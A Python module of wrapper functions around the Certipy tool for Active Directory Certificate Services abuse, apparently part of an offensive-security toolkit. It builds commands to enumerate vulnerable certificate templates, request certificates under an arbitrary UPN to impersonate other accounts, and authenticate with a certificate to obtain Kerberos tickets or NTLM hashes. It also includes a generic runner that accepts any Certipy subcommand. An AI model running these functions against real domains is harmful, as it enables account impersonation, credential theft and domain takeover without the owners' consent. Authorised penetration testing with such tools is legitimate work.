"""Certipy wrappers (by Oliver Lyak / ly4k).

AD CS enumeration and abuse (ESC1-ESC17).
Install: pip install certipy-ad   (or apt install certipy-ad on Kali)
"""
from __future__ import annotations

import shlex
from tools._async_runner import run_sync


def certipy_find(
    host: str,
    domain: str,
    username: str,
    password: str,
    vulnerable: bool = True,
    enabled: bool = True,
    text: bool = True,
    timeout: int = 180,
) -> dict:
    """Enumerate AD CS configuration and vulnerable templates."""
    cmd = [
        "certipy",
        "find",
        "-u", f"{username}@{domain}",
        "-p", password,
        "-dc-ip", host,
    ]
    if vulnerable:
        cmd.append("-vulnerable")
    if enabled:
        cmd.append("-enabled")
    if text:
        cmd.append("-text")
    return run_sync(cmd, timeout=timeout)


def certipy_req(
    host: str,
    domain: str,
    username: str,
    password: str,
    ca: str,
    template: str,
    upn: str = "",
    timeout: int = 180,
) -> dict:
    """Request a certificate from a (vulnerable) template."""
    cmd = [
        "certipy",
        "req",
        "-u", f"{username}@{domain}",
        "-p", password,
        "-dc-ip", host,
        "-ca", ca,
        "-template", template,
    ]
    if upn:
        cmd += ["-upn", upn]
    return run_sync(cmd, timeout=timeout)


def certipy_auth(
    pfx: str,
    password: str = "",
    timeout: int = 120,
) -> dict:
    """Authenticate with a certificate (pass-the-cert) to obtain TGT / NTLM hash."""
    cmd = ["certipy", "auth", "-pfx", pfx]
    if password:
        cmd += ["-password", password]
    return run_sync(cmd, timeout=timeout)


def certipy_run(
    subcommand: str,
    timeout: int = 180,
) -> dict:
    """Generic Certipy runner. subcommand is everything after the binary."""
    cmd = ["certipy"] + shlex.split(subcommand)
    return run_sync(cmd, timeout=timeout)
